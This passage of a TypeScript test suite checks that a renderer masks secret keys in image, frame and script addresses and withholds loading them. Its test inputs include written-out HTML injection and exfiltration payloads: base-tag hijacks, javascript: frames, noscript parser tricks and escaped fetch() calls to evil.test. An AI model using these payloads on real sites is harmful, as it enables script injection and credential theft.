    ["one in a drawing after it", (rest) => `${based("https://bank.test/")}${rest}<math><base href="https://evil.test/"/></math>`],
    ["there are two", (rest) => `<html><head><base href="https://bank.test/"><base href="https://evil.test/"></head>${rest}`],
    ["it is in the body, after the image", (rest) => `${rest}<base href="https://bank.test/">`],
    ["it is in capitals", (rest) => `<BASE HREF="https://bank.test/">${rest}`],
    ["it is of XML", (rest) => `<p xml:base="https://bank.test/"></p>${rest}`],
    ["one of XML is beside it", (rest) => `${based("https://bank.test/")}<p xml:base="https://evil.test/"></p>${rest}`],
    ["it is in a template", (rest) => `<template><base href="https://bank.test/"></template>${rest}`],
    ["it is in a page in the page", (rest) => `<iframe srcdoc="&lt;base href='https://evil.test/'>"></iframe>${rest}`],
    ["it is in a page of a `data:`", (rest) => `<iframe src="data:text/html,%3Cbase href='https://evil.test/'>"></iframe>${rest}`],
    ["a script makes one", (rest) => `<script>document.head.prepend(document.createElement("base"))</script>${rest}`],
    ["a script joins the word", (rest) => `<script>document.write("<ba" + "se href='https://evil.test/'>")</script>${rest}`],
    ["a rule of the page about it", (rest) => `<meta http-equiv="Content-Security-Policy" content="base-uri 'none'">${rest}`],
    ["the same rule with a code", (rest) => `<meta http-equiv="Content-Security-Policy" content="bas&#101;-uri 'none'">${rest}`],
    ["its site has a code", (rest) => `${based("https://evil.test%2f@bank.test/")}${rest}`],
    ["a script finds it by its place", (rest) => `<head><base href="https://bank.test/"><script>${EVIL}</script></head>${rest}`],
    ["a script of a file does", (rest) => `<head><base href="https://bank.test/"><script src="data:text/javascript,${EVIL}"></script></head>${rest}`],
    ["a handler does", (rest) => `${based("https://bank.test/")}<svg onload="${EVIL}"></svg>${rest}`],
    ["a page inside of it does", (rest) => `${based("https://bank.test/")}<iframe srcdoc="&lt;script>parent.${EVIL}&lt;/script>"></iframe>${rest}`],
    ["a frame with a script does", (rest) => `${based("https://bank.test/")}<iframe src="javascript:parent.${EVIL}"></iframe>${rest}`],
    ["the same with a tab as a code", (rest) => `${based("https://bank.test/")}<iframe src="java&#9;script:parent.${EVIL}"></iframe>${rest}`],
    ["the same with a line break", (rest) => `${based("https://bank.test/")}<iframe src="java\nscript:parent.${EVIL}"></iframe>${rest}`],
    ["a script that only a frame reads does", (rest) => `${based("https://bank.test/")}<noscript><!--</noscript><script>${EVIL}</script><!-- --></noscript>${rest}`],
    ["a noscript has it", (rest) => `<head><noscript><base href="https://bank.test/"></noscript></head>${rest}`],
  ])("an address of the folder on a page with a base names no site: %s", (_name, write) => {
    const page = write(`<img srcset="/${newKey()} 2x">`);
    const { addresses, more } = shownIn(open(page));
    expect(addresses).toEqual(["[hidden secret]"]);
    expect(more).toEqual([OTHERS]);
    cleanup();
    // The control: with no base, it is shown.
    expect(shownIn(open(`<img srcset="/${newKey()} 2x">`))).toEqual({ text: ONE, addresses: ["/[hidden secret]"], more: [], buttons: 1 });
  });

  it("an address on the base of the page is counted in a `src` too", () => {
    namesNone(open(`${based("https://bank.test/dir/")}<img src="${newKey()}.png">`));
    cleanup();
    namesNone(open(`${based("https://bank.test/dir/")}<iframe src="/${newKey()}"></iframe><script>${EVIL}</script>`));
  });

  it("the word base in another place is no base", () => {
    expect(shownIn(open(`<p class="base" id='base'>a:base, a database, base64, the base</p><img src="data:image/png;base64,AAAA"><img srcset="a/${newKey()} 2x">`))).toMatchObject({ addresses: ["./a/[hidden secret]"], more: [] });
  });

  // The frame reads what is in it as text, and the parser here as elements.
  it.each<[string, (k: string) => string]>([
    ["an ordinary image beside one", (k) => `<noscript>x</noscript><img src="https://bank.test/${k}">`],
    ["an image in it", (k) => `<noscript><img src="https://bank.test/${k}"></noscript>`],
    ["an image that is a comment here", (k) => `<noscript><!--</noscript><img src="https://bank.test/${k}"><!-- --></noscript>`],
    ["an attribute that ends in two places, with a code", (k) => `<noscript><i title="</noscript><iframe src='https&colon;//evil.test/?"><img src="https://bank.test/${k}">'></iframe>`],
    ["the same with no scheme", (k) => `<noscript><i title="</noscript><iframe src='//evil.test/?"><img src="https://bank.test/${k}">'></iframe>`],
    ["the same with a style", (k) => `<noscript><style></noscript><iframe src='//evil.test/?</style><img src="https://bank.test/${k}">'></iframe>`],
    ["in capitals, after the image", (k) => `<img src="https://bank.test/${k}"><NOSCRIPT></NOSCRIPT>`],
    ["it is only in a script", (k) => `<img src="https://bank.test/${k}"><script>x = "<noscript>"</script>`],
    ["only a link has the key", (k) => `<a href="https://bank.test/${k}">x</a><noscript>x</noscript>`],
    ["an address of the folder", (k) => `<noscript>x</noscript><img srcset="bank.test/${k} 2x">`],
  ])("no address of a page with a noscript is shown: %s", (_name, write) => {
    namesNone(open(write(newKey())));
  });

  // Where an address starts there is not known: the site of one that is a part of
  // another is not the one that gets the key.
  it.each<[string, (k: string) => string]>([
    ["a page in a page", (k) => `<iframe srcdoc="<img src='https://bank.test/${k}'>"></iframe>`],
    ["a part of an address with no scheme", (k) => `<iframe srcdoc="<meta http-equiv=refresh content='0;url=//evil.test/? x=https://bank.test/${k}'>"></iframe>`],
    ["a part of an address with no quotes", (k) => `<iframe srcdoc="<img src=https://evil.test/?,'https://bank.test/${k}>"></iframe>`],
    ["a part of an address with a code", (k) => `<iframe srcdoc="<img src='https&amp;colon;//evil.test/?u https://bank.test/${k}'>"></iframe>`],
    ["a page in an address", (k) => `<iframe src="data:text/html,<img src=//evil.test/?'https://bank.test/${k}>"></iframe>`],
    ["a list of attributes", (k) => `<iframe srcdoc="<img src='https://evil.test/a.png?${k}' alt='https://bank.test/'>"></iframe>`],
    ["an outer address with a line break", (k) => `<iframe srcdoc="<img src='ht\ntps:&amp;#47;/evil.test/? https://bank.test/${k}'>"></iframe>`],
    ["an outer address on a base of its own", (k) => `<iframe srcdoc="<base href='https://evil.test/'><img src='/?u https://bank.test/${k}'>"></iframe>`],
    ["a page in a page in a page", (k) => `<iframe srcdoc="<iframe srcdoc='<img src=https://bank.test/${k}>'></iframe>"></iframe>`],
    ["a script in a page in a page", (k) => `<iframe srcdoc="<script>fetch('\\x68ttps:\\x2f\\x2fevil.test/? https://bank.test/${k}')</script>"></iframe>`],
    ["a page that a script writes", (k) => `<script>document.write('<iframe srcdoc="<img src=https&amp;colon;//evil.test/?https://bank.test/${k}>"></iframe>')</script>`],
    ["no address that is known in it", (k) => `<iframe srcdoc="<img src='a.png?token=${k}'>"></iframe>`],
    ["codes in the bars", (k) => `<iframe srcdoc="<img src='https:&amp;sol;&amp;sol;bank.test/${k}'>"></iframe>`],
  ])("a text that nobody here knows how to read names no site: %s", (_name, write) => {
    const container = open(write(newKey()));
    expect(shownIn(container)).toMatchObject({ addresses: ["[hidden secret]"], buttons: 1 });
    expect(shownIn(container).more).toEqual([OTHERS]);
    expect(container.textContent).not.toMatch(/bank|evil/);
  });

  it.each<[string, (key: string) => string, string]>([
    ["a file", (k) => `img/${k}.png`, "./img/[hidden secret].png"],
    ["a folder that looks like a site", (k) => `bank.test/${k}`, "./bank.test/[hidden secret]"],
    ["from the start", (k) => `/img/${k}.png`, "/img/[hidden secret].png"],
    ["the folder above", (k) => `../bank.test/${k}`, "../bank.test/[hidden secret]"],
    ["only what is asked for", (k) => `?a=1&token=${k}`, "?a=1&[hidden secret]"],
  ])("an address of the folder of the page is not taken for a site: %s", (_name, write, line) => {
    expect(shownIn(open(`<img srcset="${write(newKey())} 2x">`))).toEqual({ text: ONE, addresses: [line], more: [], buttons: 1 });
  });

  it("codes that write an escape after the site leave only the site", () => {
    expect(shownIn(open(`<img src="https://one.test/%2f&sol;\\%5C${newKey()}?&amp;#x">`)).addresses).toEqual(["https://one.test/…"]);
  });

  it("a site that cannot be told is not shown: it is counted", () => {
    const key = newKey();
    expect(shownIn(open(`<img src="https://a b.test/${key}">`))).toEqual({ text: ONE, addresses: ["[hidden secret]"], more: [OTHERS], buttons: 1 });
    cleanup();
    expect(shownIn(open(`<img src="https://one.test/${key}"><img src="https://a b.test/${key}">`))).toEqual({
      text: MANY, addresses: ["https://one.test/[hidden secret]"], more: [`And 1 more. ${OTHERS}`], buttons: 1,
    });
  });

  const NAMED = "plainvalue1234567890";
  const five = (sign: string) => [1, 2, 3, 4, 5].reduce(encode, sign);
  it.each<[string, (k: string) => string]>([
    ["an image, a script and a noscript", (k) => `<img src="https://a.test/?api_key=${NAMED}"><script>const c={apiKey:"${k}"}</script><noscript>x</noscript>`],
    ["a link after a noscript", (k) => `<a href="https://a.test/reset?token=${NAMED}">r</a><script>k="${k}"; fetch("https://b.test/")</script><noscript></noscript>`],
    ["the second address of a script", (k) => `<script>const k="${k}"; fetch("https://ok.test/"); fetch("https://a.test/?api_key=${NAMED}")</script>`],
    ["a name with an escape in a style", (k) => `<style>p{background:url(https://a.test/${k}),url(https://b.test/?api_k\\65y=${NAMED})} q{--a:${k}}</style>`],
    ["codes in codes in codes", (k) => `<script>const k="${k}"; fetch("https://a.test/${encode(`token=${NAMED}`).replaceAll("%", "%2525252525")}")</script>`],
    ["a name with a letter in codes in codes", (k) => `<script>const k="${k}"; fetch("https://a.test/?tok${five("e")}n=${NAMED}")</script>`],
    ["an escape that another one writes", (k) => `<img src="https://a.test/?${k}&\\x67hp_${k.slice(4)}&\\x5cx67hp_${k.slice(4)}">`],
    ["a short value with a name", (k) => `<script>const k="${k}"; fetch("https://a.test/?passwd=${NAMED.slice(0, 8)}9")</script>`],
    ["codes that write an escape, in an address that is a script", (k) => `<iframe src="javascript:void fetch('https://a.test/?${k}&to%6be%5Cu%7B6e%7D=${NAMED.slice(0, 7)}%5Cu%7B75%7De1234567890')"></iframe>`],
    ["the same in a page of a \`data:\`", (k) => `<iframe src="data:text/html,<script>fetch('https://a.test/?${k}&to%6be%5Cu%7B6e%7D=${NAMED.slice(0, 7)}%5Cu%7B75%7De1234567890')</script>"></iframe>`],
    ["an escape in the script of a page in the page", (k) => `<iframe srcdoc="<script>k='${k}';fetch('https://a.test/tok\\x65n=${NAMED}')</script>"></iframe>`],
    ["entities that write an escape, in a page in the page", (k) => `<iframe srcdoc="<script>fetch('https://a.test/?${k}&toke&#92;x6e=${NAMED}')</script>"></iframe>`],
    ["a line break in the key", (k) => `<script>const k="${k}"</script><svg><animate to="https://a.test/${k.slice(0, 14)}&#10;${k.slice(14)}"/></svg><img srcset="https://a.test/?token=${NAMED}">`],
  ])("no key is in clear in an address that is listed beside another: %s", (_name, write) => {
    const key = newKey();
    const container = open(write(key));
    const words = `${container.innerHTML} ${heldText(write(key))}`;
    expect(shownIn(container).buttons).toBe(1);
    expect([NAMED.slice(0, 8), NAMED.slice(-8), key.slice(4, 12)].filter((part) => words.includes(part))).toEqual([]);
    // Nor in the letters of an escape.
    expect(words).not.toMatch(/plainva|1234567890/);
  });

  it("a key that is found only when another one is out is masked, and the address is still shown", () => {
    const key = newKey();
    const page = `<img src="https://a.test/?${key}&\\x67hp_${key.slice(4)}&\\x5cx67hp_${key.slice(4)}">`;
    expect(shownIn(open(page)).addresses).toEqual(["https://a.test/?[hidden secret]&[hidden secret]&[hidden secret]"]);
  });

  it("a password that this session knows, with a bar in it, is not in the site and the path", () => {
    const vault = createSecretVault();
    vault.scrub(["pass", "word: Qw3rtyUI9x/Zx8cvBNm7Lk"].join(""));
    setSecretFinder(vault.around);
    const container = open(`<img src="https://Qw3rtyUI9x/Zx8cvBNm7Lk">`);
    expect(shownIn(container)).toMatchObject({ addresses: ["[hidden secret]"], more: [OTHERS] });
  });

  it("two keys that share letters leave no part of one", () => {
    const [first, second] = ["x".repeat(16), "Qw3rtyuiopas"];
    const container = open(`<img src="https://a.test/Bearer%20${first}token=${second}/b">`);
    expect(container.innerHTML).not.toContain(second.slice(0, 8));
    expect(shownIn(container).addresses[0]).toMatch(/^https:\/\/a\.test\//);
  });

  it("a site longer than any is cut at its start, and each address reads from the left", () => {
    const site = `${"b.".repeat(140)}evil.test`;
    const container = open(`<img src="https://${site}/${newKey()}">`);
    expect(shownIn(container).addresses).toEqual([`https://…${site.slice(-253)}/[hidden secret]`]);
    expect(Array.from(container.querySelectorAll("code"), (el) => el.dir)).toEqual(["ltr"]);
  });

  it("a site with as many letters as a page can have is read, and only the addresses that are shown are written", () => {
    const image = `<img src="https://${"a".repeat(8_000_000)}/@b.test/${newKey()}">`;
    expect(shownIn(open(image)).buttons).toBe(1);
    cleanup();
    const real = URL;
    const parsed: string[] = [];
    vi.stubGlobal("URL", class extends real { constructor(...args: ConstructorParameters<typeof URL>) { super(...args); parsed.push(String(args[0])); } });
    try {
      const key = newKey();
      const finding = open(Array.from({ length: 400 }, (_, i) => `<img src="https://s${i}.test/${key}">`).join(""));
      expect(shownIn(finding)).toMatchObject({ more: ["And 395 more."] });
      const times = (i: number) => parsed.filter((address) => address === `https://s${i}.test/${key}`).length;
      expect(times(399)).toBeLessThan(times(0));
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it.each<[string, (k: string) => string]>([
    ["many addresses that nothing closes", (k) => `<style>${"p{background:url(https://a.test/ ".repeat(20_000)} ${k}</style>`],
    ["one with many spaces", (k) => `<script>fetch("https://a.test/${" a".repeat(45_000)}"); const k = "${k}"</script>`],
    ["codes in codes", (k) => `<img src="https://a.test/${"%25".repeat(100_000)}41${k}">`],
    ["many keys", () => `<img src="https://a.test/${Array.from({ length: 2000 }, newKey).join("/")}">`],
  ])("a page cannot make the list take for ever: %s", (_name, write) => {
    const page = write(newKey());
    const start = performance.now();
    expect(shownIn(open(page)).buttons).toBe(1);
    expect(performance.now() - start).toBeLessThan(5000);
  });

  it("a page with many relative addresses and codes is read for a base only once", () => {
    const page = `<p>${"&nbsp;&#98;%62".repeat(20_000)}</p>${`<img srcset="a/${newKey()} 2x">`.repeat(50)}`;
    const start = performance.now();
    expect(shownIn(open(page)).addresses).toEqual(["./a/[hidden secret]"]);
    expect(performance.now() - start).toBeLessThan(5000);
  });

  it("a diagram of a document names no site, also with a whole address, and says that there may be others", async () => {
    for (const source of ["https#58;//evil.test/?(https://bank.test/KEY", "https://bank.test/KEY", "KEY"]) {
      const key = newKey();
      const page = show(await markdown(`\`\`\`mermaid\nflowchart LR\nA@{ img: "${source.replace("KEY", key)}" }\n\`\`\``));
      await waitFor(() => expect(page.notices()).toHaveLength(1));
      namesNone(page.article());
      expect(drawn.mermaid).toEqual([]);
      cleanup();
    }
  });

  it("a document has the same list, and it follows the language with the focus in its place", async () => {
    const addresses = [1, 2].map((i) => `https://n${i}.test/${newKey()}`);
    const page = show(await markdown(`<img srcset="${addresses[0]} 1x, ${addresses[1]} 2x">`));
    await waitFor(() => expect(page.notices()).toHaveLength(1));
    const both = [1, 2].map((i) => `https://n${i}.test/[hidden secret]`);
    expect(shownIn(page.article())).toEqual({ text: MANY, addresses: both, more: [], buttons: 1 });
    page.button().focus();
    switchLocale("pt-BR");
    flush();
    expect(page.notices()[0]!.textContent).toBe("Não carregado: estes endereços têm uma senha ou chave.https://n1.test/[segredo oculto]https://n2.test/[segredo oculto]Carregar mesmo assim");
    expect(document.activeElement).toBe(page.button());
  });
});
